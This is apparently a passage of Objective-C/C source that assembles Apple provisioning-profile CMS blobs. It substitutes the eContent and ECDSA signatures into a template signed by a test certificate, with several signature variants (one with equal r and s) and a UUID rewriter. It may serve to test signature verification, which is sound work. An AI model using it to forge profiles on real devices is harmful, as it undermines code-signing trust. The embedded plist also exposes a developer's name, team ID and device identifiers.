    0x0a, 0x09, 0x09, 0x09, 0x09, 0x0a, 0x09, 0x09, 0x09, 0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x63,
    0x6f, 0x6d, 0x2e, 0x61, 0x70, 0x70, 0x6c, 0x65, 0x2e, 0x64, 0x65, 0x76, 0x65, 0x6c, 0x6f, 0x70,
    0x65, 0x72, 0x2e, 0x74, 0x65, 0x61, 0x6d, 0x2d, 0x69, 0x64, 0x65, 0x6e, 0x74, 0x69, 0x66, 0x69,
    0x65, 0x72, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x09, 0x3c, 0x73, 0x74, 0x72, 0x69,
    0x6e, 0x67, 0x3e, 0x48, 0x56, 0x34, 0x58, 0x39, 0x33, 0x56, 0x41, 0x48, 0x55, 0x3c, 0x2f, 0x73,
    0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09, 0x09, 0x09, 0x09, 0x09, 0x09, 0x09, 0x09, 0x09,
    0x09, 0x09, 0x09, 0x09, 0x09, 0x0a, 0x09, 0x3c, 0x2f, 0x64, 0x69, 0x63, 0x74, 0x3e, 0x0a, 0x09,
    0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x45, 0x78, 0x70, 0x69, 0x72, 0x61, 0x74, 0x69, 0x6f, 0x6e, 0x44,
    0x61, 0x74, 0x65, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x64, 0x61, 0x74, 0x65,
    0x3e, 0x32, 0x30, 0x32, 0x31, 0x2d, 0x30, 0x33, 0x2d, 0x31, 0x37, 0x54, 0x31, 0x37, 0x3a, 0x31,
    0x36, 0x3a, 0x30, 0x39, 0x5a, 0x3c, 0x2f, 0x64, 0x61, 0x74, 0x65, 0x3e, 0x0a, 0x09, 0x3c, 0x6b,
    0x65, 0x79, 0x3e, 0x4e, 0x61, 0x6d, 0x65, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c,
    0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x69, 0x4f, 0x53, 0x20, 0x54, 0x65, 0x61, 0x6d, 0x20,
    0x50, 0x72, 0x6f, 0x76, 0x69, 0x73, 0x69, 0x6f, 0x6e, 0x69, 0x6e, 0x67, 0x20, 0x50, 0x72, 0x6f,
    0x66, 0x69, 0x6c, 0x65, 0x3a, 0x20, 0x63, 0x6f, 0x6d, 0x2e, 0x7a, 0x6a, 0x78, 0x2e, 0x7a, 0x78,
    0x74, 0x6f, 0x75, 0x63, 0x68, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09,
    0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x50, 0x72, 0x6f, 0x76, 0x69, 0x73, 0x69, 0x6f, 0x6e, 0x65, 0x64,
    0x44, 0x65, 0x76, 0x69, 0x63, 0x65, 0x73, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c,
    0x61, 0x72, 0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x09, 0x3c, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67,
    0x3e, 0x35, 0x37, 0x61, 0x39, 0x35, 0x65, 0x38, 0x31, 0x38, 0x65, 0x31, 0x37, 0x66, 0x39, 0x31,
    0x33, 0x39, 0x66, 0x38, 0x32, 0x32, 0x38, 0x64, 0x38, 0x32, 0x33, 0x65, 0x37, 0x63, 0x32, 0x35,
    0x38, 0x32, 0x38, 0x63, 0x30, 0x65, 0x35, 0x64, 0x64, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e,
    0x67, 0x3e, 0x0a, 0x09, 0x09, 0x3c, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x65, 0x36, 0x33,
    0x35, 0x30, 0x34, 0x36, 0x36, 0x65, 0x61, 0x31, 0x63, 0x35, 0x33, 0x62, 0x31, 0x38, 0x66, 0x62,
    0x36, 0x31, 0x33, 0x34, 0x36, 0x63, 0x34, 0x38, 0x32, 0x36, 0x66, 0x39, 0x66, 0x33, 0x34, 0x31,
    0x39, 0x30, 0x62, 0x30, 0x37, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09,
    0x09, 0x3c, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x32, 0x61, 0x62, 0x30, 0x63, 0x30, 0x64,
    0x34, 0x33, 0x33, 0x65, 0x61, 0x35, 0x38, 0x39, 0x64, 0x65, 0x32, 0x34, 0x32, 0x33, 0x39, 0x62,
    0x32, 0x61, 0x62, 0x62, 0x66, 0x36, 0x65, 0x34, 0x32, 0x39, 0x34, 0x39, 0x31, 0x65, 0x65, 0x34,
    0x37, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09, 0x3c, 0x2f, 0x61, 0x72,
    0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x4c, 0x6f, 0x63, 0x61, 0x6c,
    0x50, 0x72, 0x6f, 0x76, 0x69, 0x73, 0x69, 0x6f, 0x6e, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a,
    0x09, 0x3c, 0x74, 0x72, 0x75, 0x65, 0x2f, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x54,
    0x65, 0x61, 0x6d, 0x49, 0x64, 0x65, 0x6e, 0x74, 0x69, 0x66, 0x69, 0x65, 0x72, 0x3c, 0x2f, 0x6b,
    0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x61, 0x72, 0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x09, 0x3c,
    0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x48, 0x56, 0x34, 0x58, 0x39, 0x33, 0x56, 0x41, 0x48,
    0x55, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09, 0x3c, 0x2f, 0x61, 0x72,
    0x72, 0x61, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x54, 0x65, 0x61, 0x6d, 0x4e,
    0x61, 0x6d, 0x65, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x73, 0x74, 0x72, 0x69,
    0x6e, 0x67, 0x3e, 0x4a, 0x69, 0x6e, 0x67, 0x78, 0x75, 0x61, 0x6e, 0x20, 0x5a, 0x68, 0x61, 0x6e,
    0x67, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65, 0x79,
    0x3e, 0x54, 0x69, 0x6d, 0x65, 0x54, 0x6f, 0x4c, 0x69, 0x76, 0x65, 0x3c, 0x2f, 0x6b, 0x65, 0x79,
    0x3e, 0x0a, 0x09, 0x3c, 0x69, 0x6e, 0x74, 0x65, 0x67, 0x65, 0x72, 0x3e, 0x37, 0x3c, 0x2f, 0x69,
    0x6e, 0x74, 0x65, 0x67, 0x65, 0x72, 0x3e, 0x0a, 0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x55, 0x55,
    0x49, 0x44, 0x3c, 0x2f, 0x6b, 0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x73, 0x74, 0x72, 0x69, 0x6e,
    0x67, 0x3e, 0x31, 0x36, 0x39, 0x62, 0x30, 0x62, 0x35, 0x34, 0x2d, 0x35, 0x34, 0x34, 0x65, 0x2d,
    0x34, 0x34, 0x63, 0x30, 0x2d, 0x38, 0x36, 0x61, 0x61, 0x2d, 0x34, 0x31, 0x33, 0x61, 0x31, 0x61,
    0x63, 0x64, 0x36, 0x33, 0x66, 0x65, 0x3c, 0x2f, 0x73, 0x74, 0x72, 0x69, 0x6e, 0x67, 0x3e, 0x0a,
    0x09, 0x3c, 0x6b, 0x65, 0x79, 0x3e, 0x56, 0x65, 0x72, 0x73, 0x69, 0x6f, 0x6e, 0x3c, 0x2f, 0x6b,
    0x65, 0x79, 0x3e, 0x0a, 0x09, 0x3c, 0x69, 0x6e, 0x74, 0x65, 0x67, 0x65, 0x72, 0x3e, 0x31, 0x3c,
    0x2f, 0x69, 0x6e, 0x74, 0x65, 0x67, 0x65, 0x72, 0x3e, 0x0a, 0x3c, 0x2f, 0x64, 0x69, 0x63, 0x74,
    0x3e, 0x0a, 0x3c, 0x2f, 0x70, 0x6c, 0x69, 0x73, 0x74, 0x3e, 0xa0, 0x82, 0x01, 0x54, 0x30, 0x82,
    0x01, 0x50, 0x30, 0x81, 0xf6, 0xa0, 0x03, 0x02, 0x01, 0x02, 0x02, 0x14, 0x16, 0x43, 0x3b, 0xc8,
    0xd0, 0xcc, 0x7c, 0x81, 0x1f, 0xc9, 0x89, 0x13, 0x5d, 0x4d, 0xfe, 0x0b, 0x81, 0x3a, 0xf2, 0xd5,
    0x30, 0x0a, 0x06, 0x08, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02, 0x30, 0x17, 0x31, 0x15,
    0x30, 0x13, 0x06, 0x03, 0x55, 0x04, 0x03, 0x0c, 0x0c, 0x54, 0x65, 0x73, 0x74, 0x45, 0x43, 0x53,
    0x69, 0x67, 0x6e, 0x65, 0x72, 0x30, 0x1e, 0x17, 0x0d, 0x32, 0x34, 0x30, 0x31, 0x30, 0x31, 0x30,
    0x30, 0x30, 0x30, 0x30, 0x30, 0x5a, 0x17, 0x0d, 0x33, 0x35, 0x30, 0x31, 0x30, 0x31, 0x30, 0x30,
    0x30, 0x30, 0x30, 0x30, 0x5a, 0x30, 0x17, 0x31, 0x15, 0x30, 0x13, 0x06, 0x03, 0x55, 0x04, 0x03,
    0x0c, 0x0c, 0x54, 0x65, 0x73, 0x74, 0x45, 0x43, 0x53, 0x69, 0x67, 0x6e, 0x65, 0x72, 0x30, 0x59,
    0x30, 0x13, 0x06, 0x07, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x02, 0x01, 0x06, 0x08, 0x2a, 0x86, 0x48,
    0xce, 0x3d, 0x03, 0x01, 0x07, 0x03, 0x42, 0x00, 0x04, 0x8a, 0x24, 0x93, 0xf0, 0x1e, 0x81, 0x32,
    0x60, 0xa6, 0xef, 0x06, 0x72, 0x75, 0x57, 0xf6, 0x26, 0x46, 0x12, 0x50, 0xa6, 0xa2, 0xa0, 0x36,
    0xc7, 0x4d, 0x3b, 0x81, 0x62, 0x76, 0x6f, 0xba, 0x79, 0xda, 0x8d, 0x7a, 0x00, 0xb2, 0x96, 0xa9,
    0x2f, 0xc3, 0xa0, 0x3d, 0x59, 0x03, 0x18, 0xbf, 0xa4, 0x51, 0x64, 0xcd, 0xfb, 0xf9, 0xa0, 0x20,
    0xb2, 0x1f, 0x8f, 0xfe, 0x8e, 0x5c, 0x62, 0x9b, 0xb2, 0xa3, 0x20, 0x30, 0x1e, 0x30, 0x0f, 0x06,
    0x03, 0x55, 0x1d, 0x13, 0x01, 0x01, 0xff, 0x04, 0x05, 0x30, 0x03, 0x01, 0x01, 0xff, 0x30, 0x0b,
    0x06, 0x03, 0x55, 0x1d, 0x0f, 0x04, 0x04, 0x03, 0x02, 0x01, 0xc6, 0x30, 0x0a, 0x06, 0x08, 0x2a,
    0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02, 0x03, 0x49, 0x00, 0x30, 0x46, 0x02, 0x21, 0x00, 0xa4,
    0x64, 0xee, 0x3f, 0x16, 0xfa, 0x51, 0x61, 0x90, 0xc8, 0x7b, 0x30, 0x21, 0xe1, 0x23, 0x43, 0xc9,
    0x0f, 0xb3, 0x3d, 0x81, 0x99, 0xa8, 0x66, 0x72, 0x00, 0x54, 0xe4, 0x80, 0xda, 0xfa, 0xb1, 0x02,
    0x21, 0x00, 0xdd, 0xce, 0x54, 0x8a, 0x7d, 0x49, 0xf9, 0xc4, 0x8e, 0x24, 0x26, 0x33, 0x47, 0x66,
    0xb5, 0xfb, 0xc9, 0xe5, 0xf3, 0x71, 0x7d, 0x24, 0xd4, 0x0d, 0x16, 0xa7, 0xff, 0x38, 0x83, 0x0d,
    0x52, 0xf0, 0x31, 0x82, 0x01, 0x3f, 0x30, 0x82, 0x01, 0x3b, 0x02, 0x01, 0x01, 0x30, 0x2f, 0x30,
    0x17, 0x31, 0x15, 0x30, 0x13, 0x06, 0x03, 0x55, 0x04, 0x03, 0x0c, 0x0c, 0x54, 0x65, 0x73, 0x74,
    0x45, 0x43, 0x53, 0x69, 0x67, 0x6e, 0x65, 0x72, 0x02, 0x14, 0x16, 0x43, 0x3b, 0xc8, 0xd0, 0xcc,
    0x7c, 0x81, 0x1f, 0xc9, 0x89, 0x13, 0x5d, 0x4d, 0xfe, 0x0b, 0x81, 0x3a, 0xf2, 0xd5, 0x30, 0x0d,
    0x06, 0x09, 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01, 0x05, 0x00, 0xa0, 0x81, 0xa1,
    0x30, 0x18, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x03, 0x31, 0x0b, 0x06,
    0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x01, 0x30, 0x1c, 0x06, 0x09, 0x2a, 0x86,
    0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x05, 0x31, 0x0f, 0x17, 0x0d, 0x32, 0x36, 0x31, 0x32, 0x33,
    0x30, 0x30, 0x30, 0x30, 0x35, 0x31, 0x31, 0x5a, 0x30, 0x2f, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86,
    0xf7, 0x0d, 0x01, 0x09, 0x04, 0x31, 0x22, 0x04, 0x20, 0xf5, 0x17, 0x0a, 0x79, 0x5f, 0x8a, 0xae,
    0x93, 0xad, 0x96, 0x2d, 0xb9, 0x43, 0x98, 0xfc, 0x30, 0xb4, 0x5b, 0xad, 0x54, 0xdc, 0x9b, 0x79,
    0x35, 0xe5, 0xc4, 0xda, 0x85, 0xac, 0x6c, 0x4e, 0xd4, 0x30, 0x36, 0x06, 0x09, 0x2a, 0x86, 0x48,
    0x86, 0xf7, 0x0d, 0x01, 0x09, 0x0f, 0x31, 0x29, 0x30, 0x27, 0x30, 0x0b, 0x06, 0x09, 0x60, 0x86,
    0x48, 0x01, 0x65, 0x03, 0x04, 0x01, 0x2a, 0x30, 0x0b, 0x06, 0x09, 0x60, 0x86, 0x48, 0x01, 0x65,
    0x03, 0x04, 0x01, 0x16, 0x30, 0x0b, 0x06, 0x09, 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x01,
    0x02, 0x30, 0x0a, 0x06, 0x08, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02, 0x04, 0x46, 0x30,
    0x44, 0x02, 0x20, 0x77, 0xfa, 0x8f, 0x2a, 0xfc, 0x5d, 0x93, 0x23, 0xbb, 0x70, 0x25, 0x1e, 0x8d,
    0x55, 0xbf, 0xec, 0x80, 0x69, 0x6c, 0x42, 0x4e, 0xe4, 0xe9, 0x0a, 0x8d, 0x60, 0xb0, 0xeb, 0x1f,
    0xee, 0x92, 0x7d, 0x02, 0x20, 0x77, 0xfa, 0x8f, 0x2a, 0xfc, 0x5d, 0x93, 0x23, 0xbb, 0x70, 0x25,
    0x1e, 0x8d, 0x55, 0xbf, 0xec, 0x80, 0x69, 0x6c, 0x42, 0x4e, 0xe4, 0xe9, 0x0a, 0x8d, 0x60, 0xb0,
    0xeb, 0x1f, 0xee, 0x92, 0x7d,
};

static const uint8_t kKPP17SigValid[70] = {
    0x30, 0x44, 0x02, 0x20, 0x7c, 0x74, 0x88, 0x1d, 0x1c, 0x1f, 0x08, 0x05, 0x9c, 0xcb, 0xe6, 0x30,
    0x55, 0xd2, 0x53, 0xf1, 0x36, 0x09, 0x4f, 0xbe, 0x44, 0xa2, 0xc9, 0xfd, 0x12, 0xdc, 0x40, 0xd3,
    0x8b, 0x2d, 0x47, 0x61, 0x02, 0x20, 0x7f, 0x63, 0x8f, 0x4b, 0xdd, 0x29, 0xc9, 0xc5, 0xe6, 0xbe,
    0xa9, 0x35, 0x06, 0x40, 0xc8, 0x80, 0x36, 0xa4, 0x58, 0x8d, 0xdf, 0x5d, 0xe2, 0xd8, 0x63, 0xe9,
    0x64, 0x5a, 0xfb, 0x12, 0x72, 0xda,
};

static const uint8_t kKPP17SigL1[70] = {
    0x30, 0x44, 0x02, 0x20, 0x77, 0xfa, 0x8f, 0x2a, 0xfc, 0x5d, 0x93, 0x23, 0xbb, 0x70, 0x25, 0x1e,
    0x8d, 0x55, 0xbf, 0xec, 0x80, 0x69, 0x6c, 0x42, 0x4e, 0xe4, 0xe9, 0x0a, 0x8d, 0x60, 0xb0, 0xeb,
    0x1f, 0xee, 0x92, 0x7d, 0x02, 0x20, 0x77, 0xfa, 0x8f, 0x2a, 0xfc, 0x5d, 0x93, 0x23, 0xbb, 0x70,
    0x25, 0x1e, 0x8d, 0x55, 0xbf, 0xec, 0x80, 0x69, 0x6c, 0x42, 0x4e, 0xe4, 0xe9, 0x0a, 0x8d, 0x60,
    0xb0, 0xeb, 0x1f, 0xee, 0x92, 0x7d,
};

static const uint8_t kKPP17SigL2[71] = {
    0x30, 0x45, 0x02, 0x21, 0x00, 0xef, 0xf5, 0x1e, 0x55, 0xf8, 0xbb, 0x26, 0x47, 0x76, 0xe0, 0x4a,
    0x3d, 0x1a, 0xab, 0x7f, 0xd9, 0x00, 0xd2, 0xd8, 0x84, 0x9d, 0xc9, 0xd2, 0x15, 0x1a, 0xc1, 0x61,
    0xd6, 0x3f, 0xdd, 0x24, 0xfa, 0x02, 0x20, 0x77, 0xfa, 0x8f, 0x2a, 0xfc, 0x5d, 0x93, 0x23, 0xbb,
    0x70, 0x25, 0x1e, 0x8d, 0x55, 0xbf, 0xec, 0x80, 0x69, 0x6c, 0x42, 0x4e, 0xe4, 0xe9, 0x0a, 0x8d,
    0x60, 0xb0, 0xeb, 0x1f, 0xee, 0x92, 0x7d,
};

static const uint8_t kKPP17SigL3[70] = {
    0x30, 0x44, 0x02, 0x20, 0x72, 0xa1, 0x99, 0x47, 0xf9, 0xf1, 0x4a, 0x90, 0x8d, 0xba, 0xe8, 0x88,
    0x40, 0xe4, 0x3f, 0xdf, 0x97, 0x0d, 0x60, 0xdf, 0x4b, 0xca, 0xfa, 0x3a, 0x9a, 0x63, 0x38, 0x9c,
    0x36, 0x6c, 0x92, 0x60, 0x02, 0x20, 0x7d, 0x53, 0x85, 0x0d, 0xfe, 0xc9, 0xdb, 0xb6, 0xe9, 0x25,
    0x61, 0xb4, 0xd9, 0xc7, 0x3f, 0xf9, 0x69, 0xc5, 0x77, 0xa5, 0x51, 0xfe, 0xd7, 0xda, 0x80, 0x5e,
    0x29, 0x3a, 0x09, 0x70, 0x92, 0x9a,
};


typedef struct {
    uint8_t tag;
    size_t tlvOff;
    size_t tlvLen;
    size_t contentOff;
    size_t contentLen;
} KPP17Span;

static int KPP17ReadSpan(const uint8_t *b, size_t total, size_t off, KPP17Span *out) {
    if (!b || !out || off >= total) return 0;
    size_t p = off;
    uint8_t t = b[p++];
    if ((t & 0x1f) == 0x1f) return 0;
    if (p >= total) return 0;
    uint8_t lb = b[p++];
    size_t len = 0;
    if (!(lb & 0x80)) {
        len = lb;
    } else {
        size_t n = (size_t)(lb & 0x7f);
        if (n == 0 || n > 4 || p + n > total) return 0;
        for (size_t i = 0; i < n; i++) len = (len << 8) | b[p++];
    }
    if (len > total - p) return 0;
    out->tag = t;
    out->tlvOff = off;
    out->tlvLen = (p + len) - off;
    out->contentOff = p;
    out->contentLen = len;
    return 1;
}

static int KPP17Children(const uint8_t *b, size_t total, const KPP17Span *parent, size_t *offs, size_t maxN, size_t *nOut) {
    size_t p = parent->contentOff;
    size_t end = p + parent->contentLen;
    size_t n = 0;
    if (end > total || !nOut) return 0;
    while (p < end) {
        KPP17Span sp;
        if (!KPP17ReadSpan(b, total, p, &sp) || sp.tlvLen == 0) return 0;
        if (n >= maxN) return 0;
        offs[n++] = sp.tlvOff;
        p += sp.tlvLen;
    }
    if (p != end) return 0;
    *nOut = n;
    return 1;
}

static int KPP17IsConstructed(uint8_t tag) {
    return tag == 0x30 || tag == 0x31 || tag == 0xa0;
}

static int KPP17FindRec(const uint8_t *b, size_t total, size_t nodeOff, int depth,
                        size_t *foundEc, size_t *foundSig) {
    if (depth > 16) return 1;
    KPP17Span cur;
    if (!KPP17ReadSpan(b, total, nodeOff, &cur)) return 0;
    size_t chOffs[256], nCh = 0;
    if (!KPP17IsConstructed(cur.tag)) return 1;
    if (!KPP17Children(b, total, &cur, chOffs, 256, &nCh)) return 0;

    if (cur.tag == 0x30 && nCh >= 2 && *foundEc == (size_t)-1) {
        KPP17Span c0, a0, oct;
        if (KPP17ReadSpan(b, total, chOffs[0], &c0) && c0.tag == 0x06 && c0.contentLen == 9 &&
            memcmp(b + c0.contentOff, "\x2a\x86\x48\x86\xf7\x0d\x01\x07\x01", 9) == 0 &&
            KPP17ReadSpan(b, total, chOffs[1], &a0) && a0.tag == 0xa0 &&
            KPP17ReadSpan(b, total, a0.contentOff, &oct) && oct.tag == 0x04 && oct.tlvLen <= a0.contentLen) {
            *foundEc = oct.tlvOff;
        }
    }
    if (cur.tag == 0x30 && nCh >= 5 && nCh <= 12 && *foundSig == (size_t)-1) {
        KPP17Span lastCh;
        if (KPP17ReadSpan(b, total, chOffs[nCh - 1], &lastCh) && lastCh.tag == 0x04 &&
            lastCh.contentLen >= 50 && lastCh.contentLen <= 100 && lastCh.contentLen <= lastCh.tlvLen) {
            if (lastCh.contentOff < total && b[lastCh.contentOff] == 0x30) {
                *foundSig = lastCh.tlvOff;
            }
        }
    }
    for (size_t i = 0; i < nCh; i++) {
        if (*foundEc != (size_t)-1 && *foundSig != (size_t)-1) break;
        if (!KPP17FindRec(b, total, chOffs[i], depth + 1, foundEc, foundSig)) return 0;
    }
    return 1;
}

static int KPP17FindTargets(const uint8_t *b, size_t total, size_t *ecOffOut, size_t *sigOffOut) {
    size_t ec = (size_t)-1, sig = (size_t)-1;
    if (!KPP17FindRec(b, total, 0, 0, &ec, &sig)) return 0;
    if (ec == (size_t)-1 || sig == (size_t)-1 || ec == sig) return 0;
    *ecOffOut = ec;
    *sigOffOut = sig;
    return 1;
}

static size_t KPP17EncodeLen(uint8_t *out, size_t len) {
    if (len < 0x80) { out[0] = (uint8_t)len; return 1; }
    uint8_t tmp[8];
    size_t n = 0, v = len;
    while (v > 0 && n < sizeof(tmp)) { tmp[n++] = (uint8_t)(v & 0xff); v >>= 8; }
    out[0] = (uint8_t)(0x80 | n);
    for (size_t i = 0; i < n; i++) out[1 + i] = tmp[n - 1 - i];
    return 1 + n;
}

static size_t KPP17SizeNode(const uint8_t *b, size_t total, size_t nodeOff, int depth,
                            size_t ecOff, size_t ecLen, size_t sigOff, size_t sigLen) {
    KPP17Span cur;
    uint8_t tmp[10];
    if (depth > 16 || !KPP17ReadSpan(b, total, nodeOff, &cur)) return 0;
    if (cur.tlvOff == ecOff) return 1 + KPP17EncodeLen(tmp, ecLen) + ecLen;
    if (cur.tlvOff == sigOff) return 1 + KPP17EncodeLen(tmp, sigLen) + sigLen;
    if (!KPP17IsConstructed(cur.tag)) return cur.tlvLen;
    size_t chOffs[256], nCh = 0, inner = 0;
    if (!KPP17Children(b, total, &cur, chOffs, 256, &nCh)) return 0;
    for (size_t i = 0; i < nCh; i++) {
        size_t s = KPP17SizeNode(b, total, chOffs[i], depth + 1, ecOff, ecLen, sigOff, sigLen);
        if (s == 0 || inner > (size_t)-1 - s) return 0;
        inner += s;
    }
    return 1 + KPP17EncodeLen(tmp, inner) + inner;
}

static int KPP17EmitNode(const uint8_t *b, size_t total, size_t nodeOff, int depth,
                         size_t ecOff, const uint8_t *ec, size_t ecLen,
                         size_t sigOff, const uint8_t *sig, size_t sigLen,
                         uint8_t *out, size_t cap, size_t *pos) {
    KPP17Span cur;
    if (!pos || *pos > cap || !KPP17ReadSpan(b, total, nodeOff, &cur)) return 0;
    if (cur.tlvOff == ecOff || cur.tlvOff == sigOff) {
        const uint8_t *src = (cur.tlvOff == ecOff) ? ec : sig;
        size_t n = (cur.tlvOff == ecOff) ? ecLen : sigLen;
        uint8_t hdr[10];
        size_t hl = KPP17EncodeLen(hdr, n);
        if (n > cap - *pos || (1 + hl) > (cap - *pos - n)) return 0;
        out[(*pos)++] = 0x04;
        memcpy(out + *pos, hdr, hl); *pos += hl;
        if (n > 0) { memcpy(out + *pos, src, n); *pos += n; }
        return 1;
    }
    if (depth > 16 || !KPP17IsConstructed(cur.tag)) {
        if (cur.tlvLen > cap - *pos) return 0;
        memcpy(out + *pos, b + cur.tlvOff, cur.tlvLen);
        *pos += cur.tlvLen;
        return 1;
    }
    size_t chOffs[256], nCh = 0;
    if (!KPP17Children(b, total, &cur, chOffs, 256, &nCh)) return 0;
    size_t inner = 0;
    for (size_t i = 0; i < nCh; i++) {
        size_t cs = KPP17SizeNode(b, total, chOffs[i], depth + 1, ecOff, ecLen, sigOff, sigLen);
        if (cs == 0 || inner > (size_t)-1 - cs) return 0;
        inner += cs;
    }
    uint8_t hdr[10];
    if (inner == 0) return 0;
    size_t hl = KPP17EncodeLen(hdr, inner);
    if ((1 + hl) > (cap - *pos)) return 0;
    out[(*pos)++] = cur.tag;
    memcpy(out + *pos, hdr, hl); *pos += hl;
    for (size_t i = 0; i < nCh; i++) {
        if (!KPP17EmitNode(b, total, chOffs[i], depth + 1, ecOff, ec, ecLen, sigOff, sig, sigLen, out, cap, pos)) return 0;
    }
    return 1;
}

/* Build CMS into caller-provided buffer; returns output length or 0 on failure. */
static size_t KPP17BuildCMSInto(const uint8_t *tpl, size_t tplLen,
                                const uint8_t *ec, size_t ecLen,
                                const uint8_t *sig, size_t sigLen,
                                uint8_t *out, size_t cap) {
    if (!tpl || !ec || ecLen == 0 || !sig || sigLen == 0 || !out || cap < 16) return 0;
    size_t ecOff = 0, sigOff = 0;
    if (!KPP17FindTargets(tpl, tplLen, &ecOff, &sigOff)) return 0;
    size_t totalOut = KPP17SizeNode(tpl, tplLen, 0, 0, ecOff, ecLen, sigOff, sigLen);
    if (totalOut == 0 || totalOut > cap) return 0;
    size_t pos = 0;
    if (!KPP17EmitNode(tpl, tplLen, 0, 0, ecOff, ec, ecLen, sigOff, sig, sigLen, out, cap, &pos)) return 0;
    if (pos != totalOut) return 0;
    return pos;
}

static NSData *KPXTProf17MakeCMS(NSData *ecData, const uint8_t *sig, size_t sigLen) {
    if (!ecData.length || !sig || !sigLen) return nil;
    size_t cap = sizeof(kKPP17TplCMS) + ecData.length + 512;
    NSMutableData *out = [NSMutableData dataWithLength:cap];
    size_t used = KPP17BuildCMSInto(kKPP17TplCMS, sizeof(kKPP17TplCMS),
                                    (const uint8_t *)ecData.bytes, ecData.length,
                                    sig, sigLen, (uint8_t *)out.mutableBytes, cap);
    if (used == 0 || used > cap) return nil;
    out.length = used;
    return out;
}

static NSData *KPXTProf17FreshUUIDEContent(NSData *ecIn, NSString **outUuid) {
    NSString *s = [[NSString alloc] initWithData:ecIn encoding:NSUTF8StringEncoding];
    if (!s.length) return nil;
    NSRange kr = [s rangeOfString:@"<key>UUID</key>"];
    if (kr.location == NSNotFound) return nil;
    NSUInteger afterKey = NSMaxRange(kr);
    if (afterKey >= s.length) return nil;
    NSString *sub = [s substringFromIndex:afterKey];
    NSRange openR = [sub rangeOfString:@"<string>"];
    if (openR.location == NSNotFound) return nil;
    NSUInteger afterOpen = NSMaxRange(openR);
    if (afterOpen >= sub.length) return nil;
    NSRange closeR = [sub rangeOfString:@"</string>" options:0 range:NSMakeRange(afterOpen, sub.length - afterOpen)];
    if (closeR.location == NSNotFound) return nil;
    NSUInteger valStart = afterKey + afterOpen;
    NSUInteger valLen = closeR.location - afterOpen;
    if (valLen < 30 || valLen > 40 || valStart + valLen > s.length) return nil;
    NSString *fresh = [[NSUUID UUID] UUIDString];
    if (!fresh.length) return nil;
    NSMutableString *ms = [s mutableCopy];
    [ms replaceCharactersInRange:NSMakeRange(valStart, valLen) withString:fresh];
    if (outUuid) *outUuid = fresh;
    return [ms dataUsingEncoding:NSUTF8StringEncoding];
}

static NSData *KPXT6BuildProfD2CMS(NSData *eContentData, NSData *signerCertDER, NSArray<NSData *> *middleCerts, int sigMode) {
    if (!eContentData.length || !signerCertDER.length || (sigMode < 10 || sigMode > 13)) return nil;
    NSDictionary *scd = KPXT4ExtractCertDict(signerCertDER);
    if (!scd) return nil;

    static const uint8_t kOidData[]      = { 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x01 };
    static const uint8_t kOidSD[]        = { 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x07, 0x02 };
    static const uint8_t kOidSha256[]    = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01 };
    static const uint8_t kOidEcSha256[]  = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02 };
    static const uint8_t kOidCT[]        = { 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x09, 0x03 };
